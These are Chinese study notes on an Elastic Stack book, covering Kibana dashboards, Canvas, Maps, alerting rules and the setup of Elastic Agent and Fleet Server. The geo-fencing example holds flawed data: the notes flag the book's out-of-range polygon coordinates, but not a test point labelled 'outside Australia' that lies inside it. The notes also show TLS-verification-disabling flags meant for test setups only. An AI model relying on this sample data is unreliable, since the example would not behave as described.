> [!info] 建议复习原书图表：第 244 页 - 图 8.5 Nginx logs dashboard
> 核心结论：开箱即用的 Nginx dashboard 可视化了**源地理位置、web 服务器响应码随时间变化、常见错误类型、以及被访问最多的资源**。
> 一位工程师扫一眼就能发现异常 —— 例如**某资源上 HTTP 5xx 响应码突然开始增加**，就能**快速收窄潜在问题并在最终用户受影响前修复**。

**Dashboard 的两个交互特性**（p244-245）：

1. **Dashboard 被设计为可交互使用** —— **大多数可视化是可点击的**，可在分析时**选中并过滤值**，**dashboard 上所有组件实时更新**。
2. **顶部的通用搜索栏与时间范围过滤器**可进一步过滤数据；**在顶部应用的过滤器可被 pin（固定）到 Kibana 的各个应用之间**。
   - 例：用户在 **Nginx logs dashboard** 上 **pin 某个 hostname**，然后 **pivot 到 System overview dashboard** 以查看**该主机专属的视图** —— **被 pin 的过滤器会跨 dashboard 传递**。

**为 trips 数据集创建 dashboard**（p245-247，用 **Lens**）：

1. 导航菜单 → **Dashboards** app → **Create dashboard**
2. 点 **Create visualization** 进入 **Lens**。Lens 能**自动选择（或建议）最适合你要理解的那组字段的可视化**。
   - 要创建"行程路线频率随时间变化"的视图 → **把 `StartDate` 字段拖进 Lens**。
   - **记得用右上角时间选择器扩大可视化的时间范围**（**trip 数据跨 2018 到 2021 年**）。
   - 可从图下方的建议列表**切换可视化类型**。
3. 有了行程频率后 → **把 `Route` 字段拖到右侧的 "Break down by" 框** → 得到按 top routes 分组的行程频率。
4. 进一步微调：
   - **A.** 点右侧的 **`StartDate`** → 自定义 **Time interval**，设为 **90 days**（图更紧凑，留出更多空间展示 route 分解）
   - **B.** 为 `StartDate` 字段启用 **Group by this field first** 设置
   - **C.** 点 **Top values of Route** → 把 **Number of values 提高到 15**（每个 3 个月分组显示更多路线）
5. 点 **Save and return**（右上角）→ 可视化**自动被加入你的 dashboard** → 按需调整大小并保存 dashboard。

> [!note] 复杂 dashboard 可包含的元素类型（p247-248）
> - **Markdown text elements**
> - **Control elements**（让用户过滤被可视化的数据）
> - **Lens visualizations**（**柱状图、饼图、treemap** 等）

> [!info] 建议复习原书图表：第 245 页 - 图 8.6 A visualization of trip frequency over time；第 246 页 - 图 8.7 A trip frequency grouped by top routes；第 247 页 - 图 8.8 The end result of the visualization；第 248 页 - 图 8.9 The trips route analysis dashboard
> 核心结论：**Lens 的工作流是"拖字段 → 它建议图表 → 加 Break down by 做分组 → 调 interval / Top values 数量"**；**示例 dashboard 覆盖了路线占比、每路线总里程、平均成本、执飞机型**。

#### 8.6 Creating data-driven presentations with Canvas（p248）

**Dashboard vs Canvas 的分工**（p248-249，必背）：

| | Dashboard | **Canvas** |
|---|---|---|
| 形态 | 交互式 | **演示文稿（presentation）** |
| 擅长 | **支撑分析师**探查与 pivot 数据的工作流 | **更细粒度地控制信息呈现的视觉外观** |
| 受众 | 分析阶段使用者 | **向更偏管理层（executive）的受众呈现关键洞察** |
| 数据源 | ES 聚合 | **可由 ES 上的实时数据集驱动（live, real time）** |

> [!note] 与常规 PPT 的本质区别：**Canvas 可以用 ES 上的实时数据驱动**。

**示例 Canvas 演示的内容**（p249）：右侧渲染**总行程数、国家数、航空公司数、总飞行距离**等关键统计；**饼图**显示**商务舱与经济舱行程的占比**；**气泡图**显示**数据集中最便宜的 5 条行程路线**。可**添加图片并对齐视觉元素**以制作美观的演示。

**创建第一个 Canvas 演示**（p250-252）：

1. 导航菜单 → **Canvas** → **Create Workpad**
2. 点 **Add element** → **Chart** → **Metric**；点击 workpad 上新创建的元素，在右侧窗口显示其属性
3. 点所选元素的 **Data** 标签 → 点 **Demo data** 以**更改数据源**
4. **Canvas 支持多种数据源**：
   - **Elasticsearch SQL**（类 SQL 语法）—— 用于**拉取聚合后的数据集**
   - **Elasticsearch documents** —— 用于**过滤并检索原始文档**
   
   本例选 **Elasticsearch SQL**，输入：

```sql
SELECT count(*) as count FROM "trips"
```

5. 点 **Display** 标签定义数据在元素上的呈现方式：把 **Value 设置设为 `Value`** 并选择 **`count`** → **显示上一步 SQL 查询取回的确切值**；按需编辑视觉设置

> [!info] 建议复习原书图表：第 249 页 - 图 8.10 Canvas presentation on travel statistics；第 250 页 - 图 8.11 The data source configuration for the metric element；第 251 页 - 图 8.12 An element style configuration；第 252 页 - 图 8.13 The second Canvas page showing travel stats in relation to moon distance
> 核心结论：**Canvas 的一个 workpad 支持多页（slides）**；第二页把**总飞行里程与地球到月球的距离作对比**，并使用了**图形背景与图片、柱状图、进度轮**——说明 Canvas 的定位是"**用数据讲一个故事**"，而非做分析。

#### 8.7 Working with geospatial datasets using Maps（p253）

**ES 原生地理空间能力**（p253）：

| 类型 | 说明 |
|---|---|
| **geo-point** 字段 | 保存**单个地理位置**（**纬度/经度对**） |
| **geo-shape** 字段 | 支持编码**任意地理形状**（**线、正方形、多边形**等） |

**地理查询**（p253）：

- **`geo_distance`** —— 找出**包含距指定 geo_point 给定距离内的 geo-point** 的文档
- **`geo_bounding_box`** —— 找出 **geo-point 落在指定地理边界内**的文档

**Kibana Maps 是 ES 地理空间能力的可视化界面。**

**地理数据的价值**（p253-254）：

1. **上下文判断**：含公网地址的日志**通常含（或可被富化为）**相应主机的地理位置信息。分析师可用此上下文判断**到某些地理位置的连接是否符合预期**，或**应用性能是否因用户离计算基础设施更远而自然下降**（对网络受限型应用）。
2. **提取洞察**：例如**按城市各郊区对电商购买分组**，帮分析师理解**客户人口统计与购买偏好** —— 对**备货决策、营销推荐、产品开发周期**有用。

**底图（base layer maps）**（p254）：Kibana Maps 自带底图，**从 Elastic Maps Service（EMS）加载**。**EMS 托管地图的 tile 与 vector 图层（适用于各种缩放级别）**。底图包括**各国的行政边界图**以及**全球道路图**。

> [!warning] Important Note（p254）
> **在未联网的 Kibana 实例上，只要 ES 集群配置了有效的 Elastic 许可/订阅，EMS 可在本地托管。**
> 或者，用户可选择使用**第三方地图服务**，如 **OpenStreetMap** 或 **Web Map Service**。
> **对所有联网的 Elastic Kibana 实例，EMS 免费使用。**

##### 8.7.1 创建第一张地图（p254-256）

1. 导航菜单打开 **Maps** app → **Create map**。**默认地图包含一个 Road map 底图**。
2. **Maps 可包含多个图层**，可视化不同信息。点 **Add layer** 查看可添加的图层类型 → 选 **Documents** 图层类型，以可视化 ES 文档中的地理空间字段。
3. 数据源选 **`trips` data view**，地理空间字段选 **`StartAirportGeo`** → Add layer

**图层 1（Departure airports）属性**（p255）：

| 项 | 配置 |
|---|---|
| **A. 名称** | `Departure airports` |
| **B. Tooltip fields** | 鼠标悬停在 geo-point 上时显示。加 **`StartAirport`**、**`StartCityName`**、**`StartCountry`** |
| **C. 过滤** | 例如只看经济舱行程 → 加 `ServiceClass: "Economy"` |
| **D. Term joins** | 用于**定义地图数据的范围**。例如只显示**当前营销活动涉及的目的国家**（这些国家可存在 ES 的另一个索引里） |
| **E. 图层样式** | **自定义图标、填充色、符号大小**等 |

**图层 2（Trips，点对点路径）**（p255-256）：

- 数据源选 `trips` data view，**source 字段设为 `StartAirportGeo`**，**destination 字段设为 `EndAirportGeo`**
- **A.** 图层名设为 `Trips`
- **B.** **图层不透明度设为 50%**，以改善底图与出发机场位置的可见性
- **C.** **对该字段执行的 metrics 聚合决定所画路径的粗细**。本例要可视化**行程频率**，所以**聚合函数保持 `Count`**；按用例可改指标 —— 例如**设为 price 的 average 以可视化最贵的行程路线**，或**设为总飞行距离以可视化里程最多的路线**
- **D.** 保存并关闭图层

> [!info] 建议复习原书图表：第 254 页 - 图 8.14 A default map with the road map base layer；第 256 页 - 图 8.15 Map showing departure airports and routes；第 257 页 - 图 8.16 Map showing route frequency as a heat map；图 8.17 Map showing trips by departure country；第 258 页 - 图 8.18 Map showing the average trip cost by destination
> 核心结论：**圆形标记的浓淡与路径的粗细代表该路线的行程频率**。
> - 图 8.16：**热力图**表示行程频率，越浓的簇表示该机场出发频率越高
> - 图 8.17：**换了一张底图**——用 **World countries** 底图（因为分析粒度是国家级）；**Departure countries 图层对底图的 World Countries 图层做了 terms join**，join 字段是 trips 索引里的 departure country；最后一层选出**每个出发机场频次最高的航空公司**
> - 图 8.18：在默认道路底图之上，用 **cluster/grid 图层**可视化**每个目的城市的平均活动成本**；如预期，**西澳珀斯的平均行程成本全国最高**
>
> **Maps 也可以嵌入 Kibana dashboard，与其他可视化无缝协同。**

#### 8.8 Responding to changes in data with alerting（p258）

**为什么需要告警**（p258-259）：分析师可以交互式地探查与询问数据、找到感兴趣的事件及其对用例的影响。**但通过分析发现的感兴趣事件在系统里可能反复发生** —— **涉及人工的交互式分析工作流在这种情况下并不具备可扩展性**，因此**需要自动化检测这些事件**。

**Kibana alerting 是横跨 Kibana 所有方案的集成平台特性**：

- 安全分析师 → 用告警**应用威胁检测逻辑与相应的响应工作流**来缓解潜在问题
- 工程团队 → 用告警**发现潜在 outage 的前兆**并通知 on-call SRE 采取必要行动

**告警也可应用于 Kibana 中非方案导向的通用工作流。**

##### 8.8.1 The anatomy of an alert（p259）

**Kibana 中的告警由一条 rule 定义**。一条 rule 决定：

1. **告警背后的逻辑（condition）**
2. **该 condition 应被检查的间隔（schedule）**
3. **若检测逻辑返回任何结果数据，要执行的响应动作（actions）**

**成功匹配/检测**由 rule 返回后，**被存为一个 signal 或 alert**（取决于你使用的方案）。分析师可基于**严重性或重要性**在一个**已排优先级/已分诊的告警列表**上工作。

> [!info] 建议复习原书图表：第 259 页 - 图 8.19 A diagram illustrating alerting concepts
> 核心结论：**rule = schedule + condition + actions；检测结果 = alert/signal（持久化）**。这正是它与第 4 章 Watcher（trigger/input/condition/transform/actions）的概念映射关系。

**原书示例 rule**（p260）：

| 项 | 值 |
|---|---|
| **Schedule** | **2 minutes** |
| **Data view** | `Hosts*` |
| **Condition** | `avg(dist_util) > 70%` |
| **Actions** | ① **给 SRE 团队发邮件**，警示主机磁盘利用率已达 70%<br>② **调用云厂商 API 创建一个额外的计算实例**加入环境 |

##### 8.8.2 Creating alerting rules（p260）

**Kibana 支持多种 rule 类型**；rule 被分类为 **generic** 与 **solution-specific**，以便为安全与可观测性用例提供**丰富的方案专属上下文**。
清单：`https://www.elastic.co/guide/en/kibana/8.0/rule-types.html`

###### 示例 1：阈值型告警（Elasticsearch Query rule）（p260）

目标：**找出乘坐非首选航空公司的行程数，若最近一年该数量超过 5 则告警**。

1. 导航菜单 → **Stack Management** → **Rules and Connectors** → **Create a rule**
2. 规则命名为 **`Trips on non-preferred airlines`**
3. **规则间隔设为每 5 分钟**
4. **规则类型选 `Elasticsearch Query`**；索引设为 **`trips`**，**`size` 设为 `0`**（**只关心命中数量，不关心具体文档内容**）。本例查询取回**所有 `AirlineCode` 不为 `QF` 的行程**：

```json
{
  "query":{
    "bool": {
      "must_not": [
        {
          "term": {
            "AirlineCode": {
              "value": "QF"
            }
          }
        }
      ]
    }
  }
}
```

5. 设置规则：**最近 360 天内匹配数超过 5** 时才告警
6. 创建 **index action** 把告警写入 ES 索引。新建一个 **connector** 定义动作行为：connector 名设为 **`Index alerts`**，索引设为 **`trip-alerts`** → 保存
7. 生成的告警文档应含**供分析师理解告警上下文的元数据**。**可在双花括号中引用告警/规则参数**。文档定义为：

```json
{
    "alert_type": "non-preferred-airline",
    "alert_message": "The number of trips on non-preferred airlines has exceeded {{params.threshold}}",
    "rule_id": "{{rule.id}}",
    "rule_name": "{{rule.name}}"
}
```

> [!note] 模板变量（p261）
> **`{{params.threshold}}`、`{{rule.id}}`、`{{rule.name}}`** 会在动作执行时被替换 —— 这是 Kibana 告警 action 的通用写法。

8. 保存告警
9. **测试**：把下面这个文档**索引 5 次**，并把 `StartDate` 改成**最近一年内**的值以模拟匹配：

```json
POST trips/_doc
{
  "StartDate": "5/12/20",
  "AirlineCode": "VA",
  "StartAirport": "SYD",
  "EndAirport": "MEL"
}
```

几分钟后（取决于 rule schedule）就能在 Kibana 的 **Rules UI** 看到告警；`trip-alerts` 索引里能看到生成的告警文档。

> [!info] 建议复习原书图表：第 262 页 - 图 8.20 The Elasticsearch query rule configuration；第 263 页 - 图 8.21 Alert for trip on non-preferred airline；第 264 页 - 图 8.22 An alert document indexed into the trip-alerts index
> 核心结论：**`size: 0` + 阈值 + index connector** 是"把检测结果持久化成告警记录"的最小闭环，与第 4 章 Watcher 用例 1（`index_action` 写 `test-watcher-alerts`）是同一思路的两种实现。

###### 示例 2：地理围栏告警（Tracking containment rule）（p264）

目标：**跟踪 trips 数据中 `StartAirport` 字段的位置，若 `StartAirport` 落在澳大利亚边界之外则告警**；边界以 **GeoShape 字段**存在 ES 索引中。

**Step 1 —— 建 `country-geoshapes` 索引**：

```json
PUT country-geoshapes
{
  "mappings": {
    "properties": {
      "country": { "type": "keyword" },
      "shape":   { "type": "geo_shape" }
    }
  }
}
```

**Step 2 —— 写入澳大利亚边界的 geo-shape**：

```json
POST country-geoshapes/_doc/
{
  "country": "Australia",
  "shape": {
    "coordinates": [
      [ 
[-247.460306, -10.2091625],
           [-205.716033, -10.6577981],
           [-205.6937224, -43.9986958],
           [-247.4925917, -44.17606],
[-247.460306, -10.2091625]
      ]
    ],
    "type": "Polygon"
  }
}
```

> [!warning] 原文数据异常（p266，需注意）
> 上述坐标的"经度"值为 **-247.46 / -205.71** 等 —— **合法经度范围是 [-180, 180]**，澳大利亚实际经度约为 **113°E ~ 154°E**、纬度约为 **-10° ~ -44°**。
> **原书给出的这组坐标经度明显越界（疑为坐标系转换或排版错误）**，纬度值则与澳大利亚实际纬度范围吻合。**照抄这组坐标做 geo-containment 告警很可能得不到预期结果**，请以真实澳大利亚边界 GeoJSON 为准。

**Step 3** —— 为 `country-geoshapes` 索引在 Kibana 上创建 data view。

**Step 4 —— 建 `custom-trips` 索引**（存放带乘客当前地理位置的行程信息）：

```json
PUT custom-trips
{
  "mappings": {
    "properties": {
      "StartDate":           { "type": "date" },
      "TripID":              { "type": "keyword" },
      "CurrentGeoLocation":  { "type": "geo_point" }
    }
  }
}
```

**Step 5** —— 为 `custom-trips` 建 data view。

**Step 6-10 —— 创建规则**：

| 步骤 | 配置 |
|---|---|
| 6 | 从 **Rules and Connectors** 页面新建规则 |
| 7 | 名称设为 **`Trips outside Australia`**，间隔设为 **every minute** |
| 8 | 规则类型选 **`Tracking containment`** |
| 9 | **被跟踪实体**：索引 `custom-trips`、时间字段 **`StartDate`**、地理空间字段 **`CurrentGeoLocation`** |
| 10 | **边界**：索引 `country-geoshapes`、地理空间字段 **`shape`**、人类可读字段 **`country`**；**加一个 `country:"Australia"` 过滤器**只聚焦澳大利亚 |

> [!note] 可扩展性（p267）
> **其他边界的 geoshape 可以加到同一个索引里**，规则再按需调整即可。

**Step 11 —— index action**：把动作配置为**当实体不再被包含时（no longer contained）**执行。文档定义为：

```json
{
  "alert_type": "trip-outside-australia",
  "alert_message": "A trip travelling outside the geo boundary for Australia was found",
  "rule_id": "{{rule.id}}",
  "rule_name": "{{rule.name}}"
}
```

**Step 12 —— 保存并灌入两个测试文档**（时间戳改成你的当前浏览器时间，每个文档间隔约 1 分钟）：

```json
# Trip with location inside the boundary for Australia
POST custom-trips/_doc
{
  "StartDate": "2021-06-20T09:24:55.430Z",
  "TripID": "test-alert",
  "CurrentGeoLocation" : "-37.673298,144.843013"
}
```

```json
# Trip with location outside the boundary for Australia
POST custom-trips/_doc
{
  "StartDate": "2021-06-20T09:24:55.430Z",
  "TripID": "test-alert",
  "CurrentGeoLocation" : "-36.1248652,148.4837257"
}
```

> [!info] 建议复习原书图表：第 265 页 - 图 8.23 The GeoShape field showing the boundary used for alerting；第 267 页 - 图 8.24 The geo-containment alert configuration；第 269 页 - 图 8.25 An alert triggered for trips outside Australia；图 8.26 An alert index action for trips outside Australia
> 核心结论：**Tracking containment 规则的两要素是"被跟踪实体（geo_point + 时间字段）"与"边界（geo_shape + 可读字段）"**；动作可选 **"进入边界"** 或 **"离开边界（no longer contained）"** 时触发 —— 这是 Geo-fencing 类告警的标准形态。

#### 8.9 Summary（p269）

> [!question] 第 8 章自测
> 1. Kibana 实例是有状态还是无状态？是集群组件吗？怎么实现高可用与扩展？
> 2. Observability 由哪 6 个 app 组成？各自作用？
> 3. Security app 的 7 项能力？
> 4. Enterprise Search 的两个产品及其区别？
> 5. 5 项通用分析能力？Dashboard 与 Canvas 的分工差异？
> 6. data view 的 4 项作用？旧名叫什么？没配时间字段会怎样？
> 7. runtime field 的定义、好处与代价？本章 Route 字段的 emit 脚本？
> 8. dashboard 的两个交互特性（可点击过滤 / pin 过滤器跨应用）？
> 9. Lens 的工作流？本章把 interval 调到多少、Top values 调到多少？
> 10. Canvas 支持哪两类数据源？本章的 SQL 是什么？
> 11. geo_point 与 geo_shape 的区别？`geo_distance` 与 `geo_bounding_box` 的作用？EMS 是什么？离线怎么办？
> 12. 地图图层的 tooltip fields、term join、metrics 聚合（决定路径粗细）各是什么？
> 13. 一条 rule 由哪三部分组成？检测结果被存为什么？
> 14. 示例 1 的规则类型、索引、size、查询语句、阈值、connector 与文档模板？`{{params.threshold}}` 是什么？
> 15. 示例 2 的规则类型？被跟踪实体与边界各配置哪些字段？动作何时触发？

---

### 第 9 章 Managing Data Onboarding with Elastic Agent（p271）

> [!abstract] 本章主线
> 要构建**深入的安全或可观测性用例**（如**在错误影响用户体验前就发现它们**，或**在安全威胁扰乱业务前就阻止它们**），你必须**从技术栈的多个层次接入并摄入数据，以最大化可见性**。
> 本章探讨**持续接入与摄入新数据源**的需求与挑战，并介绍用 **Elastic Agent 与 Fleet Server** 作为**统一采集与管理工具**。

> [!tip] 本章覆盖（p272）
> - Tackling the challenges in onboarding new data sources
> - Setting up Fleet Server to manage Elastic Agent
> - Installing Elastic Agent in your environment
> - Onboarding and leveraging new data sources using Elastic Agent

**监控一个简单三层 web 应用要采集什么**（p271，4 条）：

1. **前端 web 服务器的 HTTP 请求/错误日志**
2. **应用的成功/错误日志 + 指标/traces**
3. **数据库层的指标与错误日志**
4. **来自云厂商的平台/基础设施指标与审计追踪事件**

> [!note] 为什么"持续接入"是常态（p272）
> 随着架构更复杂、以及**能力成熟后用例的覆盖面与复杂度提升**，需要接入的数据源会不断增加。
> 例：**为内部威胁而做的全面用户活动监控分析**，自然比"监控 web 服务器磁盘使用"需要**更多数据点**。
> **团队通常把这当作一个迭代过程**：先接一批高价值高影响的数据源建立监控与检测框架 → 基础能力就位后，再不断接入更多数据源以构建更复杂的用例。

#### 9.1 Technical requirements（p272）

| 方案 | 需要什么 |
|---|---|
| **standalone 部署** | 至少 **2 台虚拟机**（云或虚拟化平台）。**机器 1** 部署 ES + Kibana + Fleet；**机器 2** 部署跑 Nginx 的 web server + Elastic Agent |
| **Elastic Cloud** | 用 Elastic Cloud 供应并编排一个**启用 Fleet 的 Elastic Stack 部署**；**仍需一台虚拟机**部署 web server 与 Elastic Agent |

- 本章**复用第 6 章配置的 Nginx 网站**。
- 步骤针对 **Ubuntu 16.04** 编写；换发行版可能需小幅调整。

#### 9.2 Tackling the challenges in onboarding new data sources（p273）

**收益**：从技术栈多个层次采集数据的好处是**能把事件拼接起来，并在分析时关联跨不同组件的活动**。

**常见挑战**（p273，4 条）：

1. **获取数据源访问权限** —— 尤其当该系统**由另一个团队管理**时
2. **有效地抽取、解析并理解数据源**，使采集到的日志**在分析时有用**
3. **投入开发定制埋点或采集模块**以支持 bespoke（定制）数据源
4. **管理与应对大数据量（及关联成本）** —— 尤其**当分析/检测能力仍在成熟过程中**时

**Beats 的两个主要缺口**（p273-274，Elastic Agent 存在的理由）：

| # | 缺口 |
|---|---|
| 1 | **Beats agent 是为你所采集的数据类型专门构建的** —— 用户**需要按感兴趣的数据类型安装不同的 Beats agent** |
| 2 | **部署后管理 Beats 配置**（接入新数据源或调整采集配置，配置都在 `beats.yml` 文件里）**并非易事** —— **通常需要外部配置管理工具来部署变更**，尤其在大规模场景下 |

> [!note] 这两个需求**分别由 Elastic Agent 与 Fleet Server 解决**。

#### 9.3 Unified data collection using a single agent（p274）

**Elastic Agent 的价值**：**消除了在单个主机/端点上运行多个 Beats agent 的需要**，把采集功能**统一到单个 agent**中 → **降低在环境中部署、管理与升级多个 agent 的管理开销**。

- 运行时，**Elastic Agent 在底层编排相应的 Beats agent** 来按配置采集与发送数据。
- 除采集外，Elastic Agent 还为端点提供更多能力。**8.0 版本包含的组件**（见原书图 9.1，且**后续版本只会增加**）：

| 组件 | 作用 |
|---|---|
| **Filebeat / Metricbeat / Heartbeat** | 第 6 章已介绍的功能 |
| **Endpoint Security** | 与 Kibana 的 Security 方案协同，提供：① **从端点采集深度安全遥测数据用于安全分析**（采集的事件包括 **Windows 与 Linux 主机上的 File、Network、Process 事件**）；② **检测并响应端点上的安全威胁，如 malware 与 ransomware** |
| **osquery manager** | **osquery** 是一个**操作系统埋点框架**，可用**结构化且定义良好的格式**检索详细的主机信息。该组件支持**以 ad hoc 方式从主机抽取数据**，支撑端点上的调查与分析。schema：`https://osquery.io/schema/4.9.0/` |
| **Elastic APM Server** | 后端组件，**APM 客户端在埋点应用时用它来抽取指标与 traces**，帮助理解应用的性能特征与潜在问题。详见第 11 章 |

> [!note] standalone 模式（p275）
> **Elastic Agent 可以以 standalone 模式运行**（配置用 YAML 文件管理）；但**推荐使用 Fleet Server 在规模上集中管理 agent 配置**。

> [!info] 建议复习原书图表：第 274 页 - 图 9.1 Components of the unified agent
> 核心结论：**Elastic Agent 不是"替代 Beats"，而是"把 Beats + Endpoint + osquery + APM Server 打成一个进程并统一编排"**——这是 8.0 时代采集端的收敛方向。

#### 9.4 Managing Elastic Agent at scale with Fleet（p275）

**Fleet 由两个组件构成**：

| 组件 | 说明 |
|---|---|
| **Fleet UI** | **Kibana 上的一个应用**，提供 UI 让用户**接入与配置 agent、管理已接入的数据、并在环境中管理 agent** |
| **Fleet Server** | **后端组件**，环境中各地的 Elastic Agent **连接到它以获取 agent policy、更新与管理命令** |

**Fleet Server 的关键特性**（p275）：

- **它是 Elastic Agent 的一种特殊运行模式**，可**与你的 Elastic Stack 部署一起集中部署**。
- **可配置多个 Fleet Server 实例组成负载均衡设置**，以**扩展性能并增加可用性**。
- **Fleet Server 需要能连到底层 ES 集群才能运行。**

> [!info] 建议复习原书图表：第 276 页 - 图 9.2 Architecture with Elastic Agent and Fleet
> 核心结论（p276，三条数据流要分清）：
> 1. **Agent ↔ Fleet Server**：agent 周期性通信以**获取 policy 与管理命令**
> 2. **Fleet Server ↔ ES**：**为 agent 创建安全凭据、获取 agent policy、持久化状态**
> 3. **Agent → ES（或其他输出）**：**Elastic Agent 直接把数据发送到目标 ES 集群**（或 **Logstash / Kafka** 等其他受支持输出），**具体由 agent policy 配置**
>
> 另外：**Fleet UI 在 Kibana 上把 agent policy 存到 ES、管理 data stream 的创建，并加载 index template 与 dashboard 等 artifact**。

#### 9.5 Agent policies and integrations（p276）

**Agent policy 是什么**：**一个 YAML 文件，定义 agent 将采集并发送到 ES（或其他受支持目的地）的各种 input 与设置**。

| 运行模式 | policy 从哪来 |
|---|---|
| **standalone** | 通过 **`/etc/elastic-agent/elastic-agent.yml`** 文件配置 |
| **由 Fleet 管理** | **从 ES 获取，并在 agent 启动时自动应用** |

**Fleet 界面**（p276-277）：

- 可**创建与管理 agent policy**；**policy 创建后，用户可添加 integrations** 来定义 agent 要采集的数据源。
- **Policy 可用于按以下因素对主机做逻辑分组**：
  1. **它们运行的 workload(s)**
  2. **主机所属环境类型**（生产 / 非生产等）
  3. **所需的数据采集/埋点级别**
- **使用 Fleet 时，某台主机所运行的 policy 可被更改或重新分配** → **随数据采集需求演进而动态控制主机配置**。
- **Fleet 还可用于在一小部分主机上先测试 policy 变更，再推广到整个环境。**

**Integrations app**（p277，Kibana Management 区）：

- 展示**所有可用的数据采集模块**。
- integration **还包含为所选数据源专门设计的预打包 dashboard 与 ML job 等 artifact**。
- **若某个 integration 不可用，可使用 `Custom logs` integration** 来采集该信息。

#### 9.6 Setting up your environment（p277）

需要：① **一个带 Fleet 的 Elastic Stack 部署**（可用 Elastic Cloud，或在虚拟机上自建 standalone）；② **一台虚拟机**部署示例 workload 与一个 Elastic Agent 实例。

##### 9.6.1 Preparing your Elasticsearch deployment for Fleet（p277）

**为什么 Fleet 需要先配好安全**（p277，必背）：
**Fleet 需要使用 ES 上的 API keys 来对将要向 ES 流式发送数据的各个 agent 进行认证与授权**。因此你的 ES 部署必须开启以下安全特性：

1. **保护访问并要求对 ES 集群进行认证（authentication）**
2. **用 TLS 加密节点间通信（internode communication）**
3. **用 HTTPS 加密到 ES REST API 的通信**

> [!note] 8.0 的默认安全行为（p278，重要）
> **Elastic Stack 出厂即开启安全设置（认证与 TLS 配置）**。
> **安装时会生成一个自签名证书颁发机构（CA）**，并为内置的 **`elastic` 超级用户账号设置一个自动生成的密码**。
> 配置细节：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/configuring-stack-security.html`

> [!warning] 生产注意（p278 Note）
> **开箱即用配置使用的是自签名 TLS CA**。生产部署中，你**可能应改用公司管理的或受信任的根 CA**，以便客户端安全地与你的部署交互。

##### 9.6.2 Setting up Fleet Server to manage your agents（p278）

1. **以 `elastic` 用户登录 Kibana**，导航到侧边栏 **Management 区的 Fleet app**（**首次加载可能要一两分钟**，因为 Kibana 上要初始化 Fleet 特有的设置与配置选项）。
2. 点 Fleet 应用的 **Agents** 标签 → 去下载页下载对应 OS 的 Elastic Agent（**也可在 Fleet 界面点 Add agent 按钮进入该页面**）：

```bash
curl https://artifacts.elastic.co/downloads/beats/elastic-agent/elastic-agent-8.0.0-linux-x86_64.tar.gz --output agent.tar.gz
tar -xzf agent.tar.gz
```

3. 在 Fleet 应用点右上角 **Fleet settings**：

| 项 | 值 |
|---|---|
| **A. Fleet Server host** | **`https://<Your-Host-IP>:8220`** —— **Fleet Server 安装后监听 8220 端口** |
| **B. Elasticsearch hosts** | **`https://<Your-Host-IP>:9200`** —— ES 默认监听 9200 |
| **C. 若 ES 集群使用自签名证书** | 在 Elasticsearch output 配置里加 **`ssl.verification_mode: none`** —— **这会关闭 SSL 证书校验但仍加密到 ES 的通信**。**生产系统应使用正确签名且受信任的证书，以去掉该设置** |
| **D. 可达性** | **两个 IP（生产系统用域名）都必须能被你计划部署的所有 Elastic Agent 访问** |

保存并应用设置。

4. 在 Kibana 点 **Generate a service token** 为 Fleet Server 创建 **enrollment key**（**该 key 用于 Fleet Server 实例在注册时向 Kibana 认证**）。生成后，Kibana 还会显示用于 Fleet Server 安装与注册的命令。
5. 复制安装命令，在 Fleet Server 主机上、第 2 步解压出的 `elastic-agent` 目录内执行：

```bash
sudo ./elastic-agent install -f --fleet-server-es=https://34.151.73.248:9200 --fleet-server-service-token=<Your-Enrollment-Token>
```

6. Fleet Server 应出现在 Kibana 中。之后即可注册 Elastic Agent 来采集数据；**也可注册多个 Fleet Server 实例以扩展可管理 agent 数量或提高 Fleet 可用性。**

> [!info] 建议复习原书图表：第 280 页 - 图 9.3 The Fleet settings page；图 9.4 Enrolling a new agent；第 281 页 - 图 9.5 Fleet Server starting up successfully；图 9.6 Fleet Server shown on the Kibana UI
> 核心结论：**Fleet Server 的两个关键端口是 8220（Fleet Server 自身）与 9200（ES）**；而"**先生成 service token → 再用它安装**"是所有 Elastic 组件注册的通用模式。

#### 9.7 Collecting data from your web server using Elastic Agent（p281）

1. 在 Kibana 导航到 **Fleet → Agents 标签 → Add Agent**
2. 在**第二台虚拟机**（跑示例应用的）上下载并解压 Elastic Agent：

```bash
curl https://artifacts.elastic.co/downloads/beats/elastic-agent/elastic-agent-8.0.0-linux-x86_64.tar.gz --output agent.tar.gz
tar -xzf agent.tar.gz
```

> 可以在 Kibana UI 上选择**自定义 agent policy**，或**按默认 policy 注册 agent**。**Agent policy 可在注册之后按需更新与管理。**

3. 复制自动生成的命令，在跑示例应用的主机上、于 `elastic-agent` 目录内执行（记得把 IP 换成你的 Fleet Server IP）：

```bash
sudo ./elastic-agent install -f --url=https://34.151.73.248:8220 --enrollment-token=<Your-Enrollment-Token>
```

> [!note] 自签名证书场景（p282 Note）
> **若在 Elastic Agent 上使用自签名证书，需要在注册命令末尾加 `--insecure` 标志**。
> 这**会校验证书上的 hostname 并加密到 Fleet Server 的通信，但跳过与所用 CA 建立信任**。

> [!info] 建议复习原书图表：第 282 页 - 图 9.7 The web server endpoint enrolled and managed using Fleet
> 核心结论：**Fleet Server 的命令用 `--fleet-server-es` + `--fleet-server-service-token`；普通 Agent 的命令用 `--url`（指向 8220）+ `--enrollment-token`** —— 两组参数不要混用。

#### 9.8 Using integrations to collect data（p283）

##### 9.8.1 创建 agent policy 并分配给 agent（p283-284）

1. 导航到 Fleet 的 **Policies** 标签 → **Create agent policy**
2. 定义名称与描述 → **Create agent policy**（**新建的 policy 创建时没有任何 agent 被分配**）
3. 分配 policy 给 agent：到 **Agents** 标签 → 点你的 web server 主机名 → **Actions → Assign to a new policy** → 选 **`Linux webservers`** policy → **Assign policy**

> [!note] 几秒后 agent 就会切换到你新建的 policy。**Fleet 下 policy 可以远程重新分配**，这是相对 Beats（要改配置文件再部署）的核心优势。

##### 9.8.2 Collecting Linux system logs and metrics（p284）

**System integration** 可采集 Linux 系统日志与指标，用于监控 **CPU、运行中的进程、内存使用、网络活动、磁盘活动**等。

1. 从 **Policies** 标签打开 **`Linux webservers`** policy
2. 点 **Add integration** → 选 **System** integration
3. **启用 logs 与 metrics 的采集** → **Save integration**

> [!note] 几秒后 agent 就开始采集并发送日志与指标；**配置 integration 时相关 dashboard 也会自动加载到 Kibana**。到 Kibana 的 **Dashboard app** 打开 **`[Metrics System] Host overview`** 即可查看系统指标。

##### 9.8.3 Monitoring Nginx web server logs and metrics（p286）

**为什么**：Nginx 服务着我们的网站，监控它产生的 **access 与 error 日志**很有用；**采集服务器指标**也有助于理解性能与网站使用情况。

